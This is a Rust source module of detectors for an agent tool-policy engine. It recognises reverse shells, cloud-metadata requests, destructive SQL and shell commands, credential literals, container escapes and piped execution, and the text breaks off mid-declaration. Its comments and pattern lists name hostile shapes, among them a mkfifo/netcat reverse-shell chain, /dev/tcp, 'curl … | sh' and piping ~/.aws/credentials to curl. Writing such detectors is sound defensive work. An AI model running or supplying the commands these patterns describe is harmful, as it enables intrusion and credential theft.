//! Named detectors for tool-policy rules (`op: "detector"`).
//!
//! A detector is a small hand-written classifier for a shape that a single
//! maintainable regex cannot express — a reverse shell, a cloud-metadata
//! request, a destructive SQL statement. A rule names one as its value:
//!
//! ```json
//! { "target": "arg.command", "op": "detector", "value": "is_reverse_shell" }
//! ```
//!
//! Detectors run on the value the field profile's normaliser already
//! canonicalised (`shell` → space-joined argv with `$IFS` expanded and
//! `bash -c` unwrapped, `sql` → lowercased and comment-stripped, `url` →
//! percent-decoded with metadata hostnames aliased to their link-local IPs),
//! so each one matches *structure* rather than spelling. They must also hold
//! up on a `raw` field, because an operator can point a rule anywhere — hence
//! every detector re-canonicalises casing and whitespace itself. That pass is
//! idempotent with the normalisers, never a substitute for them.
//!
//! One detector runs *against* the grain of that and says so in its own docs:
//! [`is_double_encoded_url`] reads the encoding layer the `url` normaliser
//! strips, so on a `url` field it is silent by construction — the normaliser
//! has already defeated what it looks for. Pointing a detector at the wrong
//! field profile costs a silent miss, never a wrong match, which is why each
//! one names the shape it expects.
//!
//! Two invariants for anyone adding a detector:
//!
//! - **Register it in [`DETECTORS`]**, or `tool_rules::validate` rejects every
//!   rule that names it. That table is the write-time whitelist AND — through
//!   the admin API that publishes it — the rule editor's option list, so a
//!   detector missing from it does not exist. Its `label` and `summary` are
//!   what an operator reads when choosing one.
//! - **An unknown name never matches.** A rule minted by a newer admin than
//!   the proxy running it fails *open* on the detector rather than matching
//!   everything, which for a `block` rule would deny every call that reaches
//!   the rule. Write-time validation is the real gate; this is the backstop.
//!
//! All functions are pure: no filesystem, no DNS, no network, no panics.

/// One detector's registry entry.
pub struct DetectorInfo {
    /// Wire name — what a rule's `value` carries when `op` is `detector`.
    pub name: &'static str,
    /// Operator-facing name, rendered in the rule editor's option list.
    pub label: &'static str,
    /// One line describing what it recognises, shown under the option.
    pub summary: &'static str,
}

/// Every detector the engine knows — the single registry, and the whole
/// contract. Alphabetical by name; append-only in the sense that a shipped
/// name must keep working, because rules in customer databases name these
/// strings.
///
/// The admin API publishes this table verbatim, so the rule editor holds no
/// list of its own and a new entry reaches operators with no frontend change.
pub const DETECTORS: &[DetectorInfo] = &[
    DetectorInfo {
        name: "is_confusable_text",
        label: "Lookalike or invisible characters",
        summary: "Letters from another alphabet that render identically to the ones written, or \
                  zero-width characters splitting a word. A word written wholly in another script \
                  is ordinary text and is not flagged.",
    },
    DetectorInfo {
        name: "is_container_escape",
        label: "Container escape",
        summary: "Reaching the host from inside a container: entering another process's \
                  namespaces, the container daemon's socket, asking for privilege or the host's \
                  own namespaces, or mounting the host's filesystem root.",
    },
    DetectorInfo {
        name: "is_credential_exfil",
        label: "Credential in the arguments",
        summary: "An API key, private key or token in what the tool was asked to do — matched by \
                  its issuer's format and its length, so prose naming a key format is left alone.",
    },
    DetectorInfo {
        name: "is_destructive_command",
        label: "Destructive command",
        summary: "Deleting a root, a system folder, a home or a folder directly in it, or the whole \
                  current folder; writing onto a disk; formatting or shredding; opening the system \
                  or a home's keys to everyone. A deeper path is cleanup and is left alone.",
    },
    DetectorInfo {
        name: "is_destructive_sql",
        label: "Destructive SQL",
        summary: "Dropping a schema object, truncating a table, or a DELETE / UPDATE with no \
                  WHERE. The verb is read at the start of each statement, so one statement \
                  cannot shield another.",
    },
    DetectorInfo {
        name: "is_double_encoded_url",
        label: "Double-encoded URL",
        summary: "An address that encodes its own encoding, so a filter decoding once sees \
                  something harmless. Point this at the raw argument — marking a field as a URL \
                  already strips the layer it reads.",
    },
    DetectorInfo {
        name: "is_imds_request",
        label: "Cloud metadata request",
        summary: "Every provider's instance-metadata endpoint, including the numeric spellings \
                  of the link-local address a plain text filter misses, and the headers those \
                  services require.",
    },
    DetectorInfo {
        name: "is_obfuscated_sql",
        label: "Assembled SQL keywords",
        summary: "A statement building its own keywords rather than spelling them — a chain of \
                  character codes, a hex literal, a base64 decode, or short quoted fragments \
                  glued together — plus dynamic execution of the result.",
    },
    DetectorInfo {
        name: "is_package_install",
        label: "Package install",
        summary: "Installing third-party code with any of the common package managers, including \
                  behind a sudo wrapper, later in a command chain, with the install verb spelled \
                  as a flag, or run through the interpreter (python -m pip install).",
    },
    DetectorInfo {
        name: "is_piped_exec",
        label: "Fetched or decoded code executed",
        summary: "Content downloaded or decoded and then run — the `curl … | sh` and \
                  `base64 -d | sh` shape, whose text contains no dangerous command at all. A \
                  decode that only writes a file, or a pipe into a formatter, is not matched.",
    },
    DetectorInfo {
        name: "is_reverse_shell",
        label: "Reverse shell",
        summary: "The /dev/tcp redirect, netcat with an exec flag, socat with a shell endpoint, \
                  and the interpreter one-liners that pair a socket with a shell hand-off.",
    },
];

/// Whether `name` is a detector this build implements. The write-time gate.
pub fn is_known(name: &str) -> bool {
    DETECTORS.iter().any(|d| d.name == name)
}

/// The registered names — for an error message or a schema enum.
pub fn detector_names() -> Vec<&'static str> {
    DETECTORS.iter().map(|d| d.name).collect()
}

/// Run the named detector against an (already normalised) value.
/// `None` when the name is unknown — see the module docs for why that is not
/// a match.
pub fn detect(name: &str, value: &str) -> Option<bool> {
    match name {
        "is_confusable_text" => Some(is_confusable_text(value)),
        "is_container_escape" => Some(is_container_escape(value)),
        "is_credential_exfil" => Some(is_credential_exfil(value)),
        "is_destructive_command" => Some(is_destructive_command(value)),
        "is_destructive_sql" => Some(is_destructive_sql(value)),
        "is_double_encoded_url" => Some(is_double_encoded_url(value)),
        "is_imds_request" => Some(is_imds_request(value)),
        "is_obfuscated_sql" => Some(is_obfuscated_sql(value)),
        "is_package_install" => Some(is_package_install(value)),
        "is_piped_exec" => Some(is_piped_exec(value)),
        "is_reverse_shell" => Some(is_reverse_shell(value)),
        _ => None,
    }
}

// ─── shared canonicalisation ──────────────────────────────────────────────

/// Collapse every whitespace run to a single space, leaving case alone.
///
/// This is the input any detector must use before handing a value to
/// [`crate::config::tool_rules_normalize::shell_argv`]: that function's
/// wrapper-flag table distinguishes a **boolean** flag from a **value-taking**
/// one, and several of `sudo`'s differ only in case (`-H` set-home is boolean,
/// `-h` host takes a value). Lowercasing first collides them, and peeling then
/// swallows the wrapped command as a flag's argument — which silently removes
/// the very token the detector is looking for.
fn collapse_whitespace(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    let mut in_space = false;
    for ch in value.chars() {
        if ch.is_whitespace() {
            if !in_space && !out.is_empty() {
                out.push(' ');
            }
            in_space = true;
            continue;
        }
        in_space = false;
        out.push(ch);
    }
    while out.ends_with(' ') {
        out.pop();
    }
    out
}

/// Lowercase and collapse every whitespace run to a single space, so a
/// detector can reason about token adjacency without re-implementing the
/// normalisers. Idempotent on already-normalised input.
///
/// Safe for detectors that only compare against lowercase literals; a detector
/// that peels command wrappers must use [`collapse_whitespace`] and fold case
/// per comparison instead — see that function for why.
fn canonical(value: &str) -> String {
    collapse_whitespace(value).to_lowercase()
}

/// Split a canonical command line into tokens on whitespace, on the shell
/// punctuation that separates commands (`;`, `|`, `&`, redirects, quotes,
/// parentheses), and on `=` (so `--exec=/bin/sh` reads as a flag and its
/// argument). Splitting rather than trimming is what makes a chained command
/// legible: in `mkfifo /tmp/f;cat /tmp/f|sh -i|nc host port` neither `mkfifo`
/// nor `nc` is space-delimited, so trimming edges alone would hide both.
/// Path characters (`/`, `.`, `-`, `:`) are NOT separators, so
/// `/var/log/nc.log` stays one token and cannot be read as netcat.
fn command_tokens(canonical: &str) -> Vec<&str> {
    canonical
        .split(|c: char| c.is_whitespace() || ";|&<>()'\"`{}=".contains(c))
        .filter(|t| !t.is_empty())
        .collect()
}

/// Split a canonical SQL statement into bare word tokens — every run of
/// `[a-z0-9_]`. Punctuation, quoting and parentheses are separators, so
/// `delete/**/from"users"` (already comment-stripped by the `sql` normaliser)
/// still reads as `delete from users`.
fn word_tokens(canonical: &str) -> Vec<&str> {
    canonical
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
        .filter(|t| !t.is_empty())
        .collect()
}

/// Split a canonical command line into ONE statement per element, cutting on
/// the punctuation that ends a command (`;`, `|`, `&`). Each element carries
/// the statement's own text alongside its token list. Empty statements are
/// dropped.
///
/// The token list is [`command_tokens`] with the statement separators promoted
/// from "token boundary" to "list boundary", and it exists because a detector
/// that reads a command's *leading* token must not let one statement's head
/// answer for another's — the same reason [`is_destructive_sql`] splits on `;`
/// before reading a verb. Flat token scanning (`command_tokens`) stays correct
/// for detectors that look for a combination anywhere in a pipeline, which is
/// why both live here.
///
/// **The text is not a convenience — a caller that reads a command's argument
/// STRUCTURE must use it.** Tokenising cuts on `=` (among others), which is
/// right for finding a word anywhere in a pipeline and wrong for reading an
/// option list: it turns `--opt=value` into two tokens, and the orphaned value
/// then looks exactly like a positional operand. That is enough to hide a sink
/// from [`argv_head_is_code_sink`], so it re-tokenises the text with
/// `shell_argv`, which keeps an attached option value attached.
fn command_statements(canonical: &str) -> Vec<(&str, Vec<&str>)> {
    canonical
        .split(|c: char| ";|&".contains(c))
        .map(|statement| {
            let tokens = statement
                .split(|c: char| c.is_whitespace() || "<>()'\"`{}=".contains(c))
                .filter(|t| !t.is_empty())
                .collect::<Vec<_>>();
            (statement, tokens)
        })
        .filter(|(_, tokens): &(&str, Vec<&str>)| !tokens.is_empty())
        .collect()
}

/// Whether `sequence` (space-joined tokens) begins with `verb` as a whole
/// word. `"install react"` begins with `install` but not with `i`, so a
/// manager's short alias can sit in the same table as its long form.
fn sequence_starts_with_verb(sequence: &str, verb: &str) -> bool {
    sequence == verb || sequence.strip_prefix(verb).is_some_and(|r| r.starts_with(' '))
}

/// Whether the character before byte index `idx` could be part of the same
/// word. Used to anchor a prefix scan so `sk-` does not match inside
/// `risk-register` and `0x` does not match inside `c0x1`.
fn starts_at_word_boundary(haystack: &str, idx: usize) -> bool {
    idx == 0
        || !haystack[..idx]
            .chars()
            .next_back()
            .is_some_and(|c| c.is_ascii_alphanumeric())
}

// ─── is_reverse_shell ─────────────────────────────────────────────────────

/// Interpreter modules that open a socket. Paired with a way to hand that
/// socket a shell (below) before the detector fires — a program that merely
/// *speaks TCP* is ordinary, one that wires a socket to `/bin/sh` is not.
const SOCKET_MARKERS: &[&str] = &[
    // python
    "import socket",
    "socket.socket",
    "af_inet",
    // perl / ruby
    "io::socket",
    "tcpsocket",
    "net::telnet",
    // php
    "fsockopen",
    "stream_socket_client",
    // powershell
    "net.sockets.tcpclient",
];

/// Every spelling of the netcat binary a rule should treat as netcat.
const NETCAT_TOKENS: &[&str] = &["nc", "ncat", "netcat", "nc.traditional", "nc.openbsd"];

/// Ways an interpreter one-liner hands a socket to a shell.
const SHELL_HANDOFF_MARKERS: &[&str] = &[
    "subprocess",
    "os.dup2",
    "pty.spawn",
    "/bin/sh",
    "/bin/bash",
    "exec(",
    "system(",
];

/// A command that opens a network connection and gives the far end a shell.
///
/// The four families that cover essentially every published one-liner: the
/// bash `/dev/tcp` pseudo-device, netcat with an exec flag (or its FIFO
/// round-trip build, which needs no such flag), `socat` with a shell
/// endpoint, and an interpreter one-liner that pairs a socket with a shell
/// hand-off. Each requires the *combination*, so a program that merely opens
/// a socket or merely spawns a shell does not trip it.
pub fn is_reverse_shell(value: &str) -> bool {
    let v = canonical(value);
    let tokens = command_tokens(&v);
    let has_token = |needle: &str| tokens.contains(&needle);

    // bash / zsh network pseudo-device. No benign tool call opens one, so the
    // path alone is the signal — it is not a real device file anywhere else.
    if v.contains("/dev/tcp/") || v.contains("/dev/udp/") {
        return true;
    }

    // netcat family. `-e` / `-c` hand the connection straight to a program;
    // the FIFO round-trip (`mkfifo f; nc host port <f | sh >f`) is the build
    // used where the local nc was compiled without `-e`.
    //
    // The exec flag must appear AFTER the netcat token. A wrapper's own `-c`
    // (`sh -c 'nc -z db-host 5432'`, the standard connectivity probe) is not
    // netcat's exec flag, and reading it as one would refuse a routine health
    // check. The FIFO setup legitimately precedes the call, so it is matched
    // anywhere. `-e/bin/sh` (glued argument) is matched by prefix — splitting
    // on `=` already covers `--exec=/bin/sh`.
    if let Some(nc_at) = tokens.iter().position(|t| NETCAT_TOKENS.contains(t)) {
        let hands_off_after = tokens[nc_at + 1..].iter().any(|t| {
            matches!(*t, "-e" | "-c" | "--exec" | "--sh-exec")
                || t.starts_with("-e/")
                || t.starts_with("-c/")
        });
        if hands_off_after || has_token("mkfifo") || has_token("mknod") {
            return true;
        }
    }

    // socat with a shell endpoint on one side and a socket on the other.
    if has_token("socat")
        && (v.contains("exec:") || v.contains("system:"))
        && (v.contains("tcp") || v.contains("udp") || v.contains("openssl"))
    {
        return true;
    }

    // Interpreter one-liners: a socket AND a shell hand-off.
    let opens_socket = SOCKET_MARKERS.iter().any(|m| v.contains(m));
    let hands_off_shell = SHELL_HANDOFF_MARKERS.iter().any(|m| v.contains(m));
    opens_socket && hands_off_shell
}

// ─── is_imds_request ──────────────────────────────────────────────────────

/// Cloud instance-metadata endpoints, including the obfuscated spellings of
/// the link-local IPv4 address that resolve to the same host. The `url`
/// normaliser already aliases the known hostnames to their link-local IPs,
/// so those entries are what makes the detector work on a `raw` field too.
const IMDS_LITERALS: &[&str] = &[
    // AWS / Azure / OpenStack / DigitalOcean link-local (and its v6 form)
    "169.254.169.254",
    "fd00:ec2::254",
    // Google
    "metadata.google.internal",
    "metadata.goog",
    // Alibaba Cloud, Oracle Cloud
    "100.100.100.200",
    "192.0.0.192",
    // The same v4 address written so a naive string filter misses it.
    "2852039166",
    "0xa9fea9fe",
    "0251.0376.0251.0376",
    "0xa9.0xfe.0xa9.0xfe",
    // IPv6-mapped hex form: `[::ffff:a9fe:a9fe]`. The dotted variant
    // (`::ffff:169.254.169.254`) is already caught by the v4 literal above.
    "a9fe:a9fe",
];

/// A request aimed at a cloud instance-metadata service — the credential
/// endpoint an SSRF or a confused agent reaches for first.
///
/// Matches each provider's endpoint by address — including the obfuscated
/// spellings above — and by the header those services require, so a request
/// that reached the service through a rewritten host still carries a signal.
///
/// **The address list is enumerated, not exhaustive.** `inet_aton`-style
/// parsers accept mixed-radix dotted forms (`0xa9.254.169.254`,
/// `169.254.43518`) that this cannot enumerate; a rule that must cover those
/// pairs the detector with a `url` field profile, whose normaliser resolves
/// the host before the detector sees it.
pub fn is_imds_request(value: &str) -> bool {
    let v = canonical(value);
    if IMDS_LITERALS.iter().any(|l| v.contains(l)) {
        return true;
    }
    // Google and Azure both gate IMDS behind a header no ordinary request
    // sends; whitespace is already collapsed, so one spelling covers both
    // `Metadata: true` and `Metadata:true`.
    v.contains("metadata-flavor") || v.contains("metadata: true") || v.contains("metadata:true")
}

// ─── is_destructive_sql ───────────────────────────────────────────────────

/// Schema objects whose `DROP` destroys them outright.
const DROPPABLE_OBJECTS: &[&str] = &[
    "table",
    "database",
    "schema",
    "index",
    "view",
    "function",
    "procedure",
    "trigger",
    "column",
    "tablespace",
    "sequence",
];

/// A statement that destroys a schema object or rewrites an unbounded row set.
///
/// Three shapes: a `DROP` of a schema object (nothing narrows it), a
/// `TRUNCATE` of a table, and a `DELETE` / `UPDATE` carrying **no `WHERE`** —
/// the qualifier is what separates "change one row" from "change every row".
/// `UPDATE … SET` without a `WHERE` is included deliberately: it is unbounded
/// data loss even though nothing is dropped.
///
/// Input is split on `;` and each statement judged on its own, because neither
/// half of a chain qualifies the other: `update t set x=1; select 1 where 1=0`
/// is still an unqualified rewrite, and `select 'drop'; drop table t` still
/// drops a table.
///
/// **The verb is read at the head of the statement**, never scanned for. Quotes
/// are token separators, so a string literal contributes ordinary tokens — a
/// scan would let `insert into notes values ('please update the set of flags')`
/// read as an unqualified UPDATE, and `insert into audit values ('drop table
/// attempt')` as a DROP. The residual gap that buys: a destructive statement
/// nested inside a `DO $$ … $$` block or a prepared statement is not the head
/// of its own statement and is not flagged.
///
/// Runs after the `sql` normaliser has stripped comments, so the split-token
/// evasions (`UN/**/ION`, `DROP/**/TABLE`) are already collapsed; this reads
/// the result rather than re-implementing that pass.
pub fn is_destructive_sql(value: &str) -> bool {
    canonical(value).split(';').any(statement_is_destructive)
}

/// One `;`-delimited statement, judged by its leading verb. See
/// [`is_destructive_sql`] for why the verb position is load-bearing.
fn statement_is_destructive(statement: &str) -> bool {
    let tokens = word_tokens(statement);
    let Some(verb) = tokens.first() else {
        return false;
    };
    match *verb {
        // `drop [if exists] <object>` / `drop <object> [if exists]` — allow a
        // little filler between the verb and the object.
        "drop" => tokens
            .iter()
            .skip(1)
            .take(3)
            .any(|t| DROPPABLE_OBJECTS.contains(t)),
        // `truncate [table] <name>` empties the table. The numeric `TRUNCATE()`
        // function of MySQL / Oracle can only appear inside an expression, never
        // as a statement's verb, so reading the verb position is what keeps
        // `select truncate(1.55, 1)` out.
        "truncate" => true,
        // An unqualified DELETE / UPDATE rewrites the whole table. A `where`
        // anywhere in THIS statement — including inside a subquery — is treated
        // as qualifying it: the alternative is a SQL parser, and erring toward
        // not firing keeps the detector usable in a block rule.
        "delete" | "update" => !tokens.contains(&"where"),
        _ => false,
    }
}

// ─── is_credential_exfil ──────────────────────────────────────────────────

/// Issued-token prefixes, each paired with the number of secret-alphabet
/// characters that must follow before the match counts. The length bound is
/// what separates a real token from prose that merely mentions one: `sk-` in
/// a sentence is followed by a space, `sk-` on a live OpenAI key is followed
/// by dozens of key characters.
///
/// Lowercase, because the shapes are matched over a lowered text — AWS's
/// `AKIA…` is read as `akia…`: the detectors' [`canonical`] form for
/// [`is_credential_exfil`], an ASCII lowering (byte offsets kept) for
/// [`find_credentials`].
const CREDENTIAL_PREFIXES: &[(&str, usize)] = &[
    ("aiza", 30),        // Google API key
    ("akia", 16),        // AWS long-lived access key id
    ("asia", 16),        // AWS STS temporary access key id
    ("dckr_pat_", 20),   // Docker Hub
    ("dop_v1_", 20),     // DigitalOcean
    ("ghp_", 20),        // GitHub personal access token
    ("gho_", 20),        // GitHub OAuth
    ("ghr_", 20),        // GitHub refresh
    ("ghs_", 20),        // GitHub server-to-server
    ("ghu_", 20),        // GitHub user-to-server
    ("github_pat_", 20), // GitHub fine-grained PAT
    ("glpat-", 20),      // GitLab
    ("hf_", 20),         // Hugging Face
    ("npm_", 20),        // npm automation token
    ("rk_live_", 20),    // Stripe restricted
    ("shpat_", 20),      // Shopify
    ("sk-", 20),         // OpenAI / Anthropic and the API-compatible field
    ("sk_live_", 20),    // Stripe secret
    ("xapp-", 20),       // Slack app-level
    ("xoxa-", 20),       // Slack workspace
    ("xoxb-", 20),       // Slack bot
    ("xoxp-", 20),       // Slack user
    ("xoxs-", 20),       // Slack session
    ("ya29.", 20),       // Google OAuth access token
];

/// A secret-shaped literal sitting in the arguments of an outbound call:
/// whether [`find_credentials`] finds one.
///
/// **This reads literals only.** A command that *reads* a credential and pipes
/// it out — `cat ~/.aws/credentials | curl -d @-` — carries no secret in its
/// own text and is not matched here; that shape is a path rule on the file
/// plus [`is_piped_exec`] on the pipeline. The prefix list is enumerated per
/// vendor, so a format not in it is not covered.
pub fn is_credential_exfil(value: &str) -> bool {
    !credential_spans(&canonical(value)).is_empty()
}

/// The byte ranges of `text` holding a secret-shaped literal — the one list of
/// token shapes, read by [`is_credential_exfil`] and by the session export's
/// redaction.
///
/// Three shapes: an issued token matching one of the vendor prefixes above
/// with a long enough key body after it, a PEM private-key block, and a JWT
/// (three dot-separated segments opening with a base64 `{`). Each requires
/// length or structure beyond the prefix, so prose that names a credential
/// format does not fire.
///
/// The shapes are matched case-insensitively over an ASCII lowering of the
/// text, which keeps every byte offset, so each range indexes `text` itself
/// and falls on a char boundary (every shape starts and ends on an ASCII
/// byte). [`is_credential_exfil`] reads the same shapes over the detectors'
/// [`canonical`] form, whose Unicode lowering can also fold a non-ASCII
/// letter (the Kelvin sign) into a shape this byte-exact reading does not see.
/// A PEM block runs from its `-----BEGIN` through its `-----END …-----`
/// footer, or to the end of the text without one; any `-----BEGIN` counts once
/// the text names a private key anywhere. The ranges are sorted and disjoint.
pub fn find_credentials(text: &str) -> Vec<std::ops::Range<usize>> {
    credential_spans(&text.to_ascii_lowercase())
}

/// The credential shapes in `v`, an already lowered text, as byte ranges of
/// `v`.
fn credential_spans(v: &str) -> Vec<std::ops::Range<usize>> {
    let mut found: Vec<std::ops::Range<usize>> = Vec::new();

    // A PEM private key is unambiguous: the armour exists for no other reason.
    if v.contains("-----begin") && collapse_whitespace(v).contains("private key") {
        for (idx, _) in v.match_indices("-----begin") {
            found.push(idx..pem_block_end(v, idx));
        }
    }

    for (prefix, min_body) in CREDENTIAL_PREFIXES {
        for (idx, _) in v.match_indices(prefix) {
            if !starts_at_word_boundary(v, idx) {
                continue;
            }
            let body = v[idx + prefix.len()..]
                .bytes()
                .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-'))
                .count();
            if body >= *min_body {
                found.push(idx..idx + prefix.len() + body);
            }
        }
    }

    found.extend(jwt_spans(v));
    merge_ranges(found)
}

/// Where the PEM block opened at `begin` ends: past the `-----` closing its
/// `-----end` footer, else at the end of the text.
fn pem_block_end(v: &str, begin: usize) -> usize {
    let Some(footer) = v[begin..].find("-----end").map(|at| begin + at) else {
        return v.len();
    };
    let after = footer + "-----end".len();
    match v[after..].find("-----") {
        Some(at) => after + at + "-----".len(),
        None => v.len(),
    }
}

/// `ranges` sorted, overlapping or touching ones folded into one.
fn merge_ranges(mut ranges: Vec<std::ops::Range<usize>>) -> Vec<std::ops::Range<usize>> {
    ranges.sort_by_key(|r| (r.start, r.end));
    let mut merged: Vec<std::ops::Range<usize>> = Vec::with_capacity(ranges.len());
    for r in ranges {
        match merged.last_mut() {
            Some(last) if r.start <= last.end => last.end = last.end.max(r.end),
            _ => merged.push(r),
        }
    }
    merged
}

/// The JWTs in `v`: `eyJ`-prefixed (base64 of `{"`), two dots, and long
/// enough that a word merely starting with those letters cannot reach it.
fn jwt_spans(v: &str) -> Vec<std::ops::Range<usize>> {
    let mut spans = Vec::new();
    for (idx, _) in v.match_indices("eyj") {
        if !starts_at_word_boundary(v, idx) {
            continue;
        }
        let len = v[idx..]
            .bytes()
            .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-' | b'.' | b'='))
            .count();
        let token = &v[idx..idx + len];
        if token.matches('.').count() >= 2 && token.len() >= 60 {
            spans.push(idx..idx + len);
        }
    }
    spans
}

// ─── is_container_escape ──────────────────────────────────────────────────

/// A command that breaks a container's isolation — reaching the host's
/// namespaces, its docker socket, or its filesystem root.
///
/// The signals are the ones with no ordinary in-container use: entering
/// another process's namespaces (`nsenter`, `/proc/1/ns`), talking to the
/// daemon that can start a privileged sibling (`docker.sock`), asking for
/// privilege or the host's own namespaces (`--privileged`, `--pid=host`),
/// bind-mounting the host root, the cgroup-v1 `release_agent` write, and the
/// capability/user-namespace helpers (`capsh`, `unshare -r`).
///
/// Ordinary container work — `docker build`, `docker ps`, a project-directory
/// bind mount — touches none of them.
pub fn is_container_escape(value: &str) -> bool {
    let v = canonical(value);

    // Host reach that needs no flag parsing to recognise.
    if v.contains("docker.sock") || v.contains("/proc/1/ns") || v.contains("release_agent") {
        return true;
    }
    if mounts_host_root(&v) {
        return true;
    }

    let tokens = command_tokens(&v);
    if tokens.contains(&"nsenter") || tokens.contains(&"capsh") || tokens.contains(&"--privileged")
    {
        return true;
    }

    for pair in tokens.windows(2) {
        // `--pid=host` arrives split on `=`; `--pid host` is the same flag
        // spelled apart, so the pair is what to read rather than either token.
        if matches!(pair[0], "--pid" | "--ipc" | "--uts" | "--userns") && pair[1] == "host" {
            return true;
        }
        // Bind-mounting the host root: `-v /:/host`, `--volume /:/mnt`.
        if matches!(pair[0], "-v" | "--volume") && pair[1].starts_with("/:") {
            return true;
        }
    }

    // A new user namespace with the caller mapped to uid 0. `unshare` alone
    // has legitimate uses, the root mapping is what makes it an escape step.
    tokens.contains(&"unshare")
        && tokens
            .iter()
            .any(|t| matches!(*t, "-r" | "--map-root-user"))
}

/// Whether any `--mount` option list names the host filesystem root as its
/// source.
///
/// Read as a comma-delimited key/value list rather than as one anchored
/// substring, because the keys may appear in any order (so `source=/` need not
/// be followed by a comma) and `src` is a documented alias for `source`. The
/// short `-v /:/host` form is a plain token and is matched by the flag-pair
/// scan instead.
///
/// The value must be exactly `/` — `source=/data` mounts a directory, which is
/// ordinary.
fn mounts_host_root(canonical: &str) -> bool {
    canonical.split_whitespace().any(|word| {
        word.split(',').any(|part| {
            let Some((key, value)) = part.split_once('=') else {
                return false;
            };
            matches!(key.trim_start_matches('-'), "source" | "src")
                && value.trim_matches(['"', '\'']) == "/"
        })
    })
}

// ─── is_package_install ───────────────────────────────────────────────────

/// Package managers and the sub-command sequences that install with them.
/// A verb may be several words (`uv pip install`, `dotnet add package`) — it
/// is matched against the joined token sequence, so one table covers both.
const INSTALL_COMMANDS: &[(&str, &[&str])] = &[
    ("apk", &["add"]),
    ("apt", &["install"]),
    ("apt-get", &["install"]),
    ("brew", &["install"]),
    ("bun", &["add", "install"]),
    ("bundle", &["add", "install"]),
    ("cargo", &["install", "add"]),
    ("choco", &["install"]),
    ("composer", &["require", "install"]),
    ("conda", &["install"]),
    ("dnf", &["install"]),
    ("dotnet", &["add package"]),
    ("gem", &["install"]),
    ("go", &["install", "get"]),
    ("mamba", &["install"]),
    ("nuget", &["install"]),
    ("npm", &["install", "i", "add", "ci"]),
    ("pacman", &["-s"]),
    ("pip", &["install"]),
    ("pip3", &["install"]),
    ("pipx", &["install"]),
    ("pnpm", &["add", "install"]),
    ("poetry", &["add", "install"]),
    // The officially recommended pip invocation reaches the installer through
    // the interpreter, so the manager token is `python`, not `pip`.
    ("python", &["-m pip install", "-m pipx install"]),
    ("python3", &["-m pip install", "-m pipx install"]),
    ("uv", &["pip install", "add", "sync", "tool install"]),
    ("winget", &["install"]),
    ("yarn", &["add", "install"]),
    ("yum", &["install"]),
    ("zypper", &["install"]),
];

/// A command that installs a package — the step that pulls third-party code
/// onto the machine an agent is working on.
///
/// The manager must lead a command and the install verb be the sequence that
/// follows it, so a statement that merely *mentions* one (`pip list | grep
/// install`) does not fire. "A command" is
/// [`crate::config::tool_rules_normalize::shell_argv`]'s notion, which is what
/// makes `git pull; sudo apt-get install -y curl` match: it splits the chain
/// per statement and peels the `sudo` wrapper, so the manager heads a candidate
/// vector even though it is neither the value's first token nor its
/// statement's.
///
/// The manager list is enumerated — a manager not in it is not covered, and
/// neither is a direct install from a URL, which is [`is_piped_exec`]'s shape.
pub fn is_package_install(value: &str) -> bool {
    // Case-preserving: `shell_argv` peels wrappers, and its flag table reads
    // case. Comparisons below fold case per token instead.
    let spaced = collapse_whitespace(value);
    crate::config::tool_rules_normalize::shell_argv(&spaced)
        .iter()
        .any(|argv| argv_is_install(argv))
}

/// Whether one candidate command vector is a package install.
fn argv_is_install(argv: &[&str]) -> bool {
    let Some((manager, rest)) = argv.split_first() else {
        return false;
    };
    let Some((_, verbs)) = INSTALL_COMMANDS
        .iter()
        .find(|(m, _)| manager.eq_ignore_ascii_case(m))
    else {
        return false;
    };
    // Two spellings of the sub-command sequence: verbatim, for a manager whose
    // verb IS a flag (`pacman -S`) or that reaches its installer through one
    // (`python -m pip install`), and with leading flags dropped, for one that
    // accepts flags before its verb (`npm --silent install`).
    let verbatim = rest.join(" ").to_ascii_lowercase();
    let unflagged = rest
        .iter()
        .skip_while(|t| t.starts_with('-'))
        .copied()
        .collect::<Vec<_>>()
        .join(" ")
        .to_ascii_lowercase();
    verbs.iter().any(|verb| {
        sequence_starts_with_verb(&verbatim, verb) || sequence_starts_with_verb(&unflagged, verb)
    })
}

// ─── is_destructive_command ───────────────────────────────────────────────

/// Top-level folders of the system: deleting one of their first-level folders
/// (`/usr/lib`, `/etc/ssh`, `/var/lib`) breaks the machine.
const SYSTEM_FOLDERS: &[&str] = &[
    "applications", "bin", "boot", "dev", "etc", "lib", "lib32", "lib64", "libx32", "library", "private",
    "proc", "sbin", "snap", "sys", "system", "usr", "var",
];

/// Second-level system folders whose own folders are the system too
/// (`/usr/local/bin`, `/var/lib/docker`).
const DEEP_SYSTEM_FOLDERS: &[(&str, &str)] = &[("usr", "lib"), ("usr", "lib64"), ("usr", "libexec"), ("var", "lib")];

/// `/usr/local`'s own system folders; any other folder in it is one package's
/// (`/usr/local/go`, `/usr/local/aws-cli`).
const LOCAL_SYSTEM_FOLDERS: &[&str] = &["bin", "etc", "include", "lib", "lib64", "sbin", "share"];

/// A home's folders whose loss or exposure cannot be undone.
const KEY_HOME_FOLDERS: &[&str] = &[".aws", ".config", ".docker", ".gnupg", ".kube", ".password-store", ".ssh"];

/// Whether a name stands for everything in the folder it is in: glob
/// characters and dots only, with a wildcard (`*`, `.*`, `.[^.]*`, `.??*`,
/// `**`, `{*,.*}`).
fn is_whole_folder_glob(name: &str) -> bool {
    name.contains(['*', '?']) && name.chars().all(|c| "*?[]^!.{},".contains(c))
}

/// Folders whose content is a cache or scratch: emptying them loses nothing
/// (`rm -rf /tmp/*`, a Dockerfile's cleanup).
const SCRATCH_FOLDERS: &[&[&str]] = &[&["tmp"], &["var", "tmp"], &["var", "cache"], &["dev", "shm"], &["library", "caches"]];

/// A home's folders that hold caches, or a tool its installer puts back
/// (`rm -rf ~/miniconda3` is how conda is uninstalled): deleting one loses no
/// one's data. The data and key folders (`.local`, `.config`, `.ssh`) are not
/// among them.
const HOME_CACHE_FOLDERS: &[&str] = &[
    ".bun", ".cache", ".cargo", ".ccache", ".cocoapods", ".conda", ".deno", ".gradle", ".m2", ".node-gyp", ".npm", ".nuget",
    ".nvm", ".oh-my-zsh", ".pnpm-store", ".pyenv", ".rbenv", ".rustup", ".sdkman", ".volta", ".vscode-server", ".yarn",
    "anaconda3", "miniconda3",
];

/// Folders under `/dev` that hold no disk: a write there loses nothing.
const NON_DISK_DEV_FOLDERS: &[&str] =
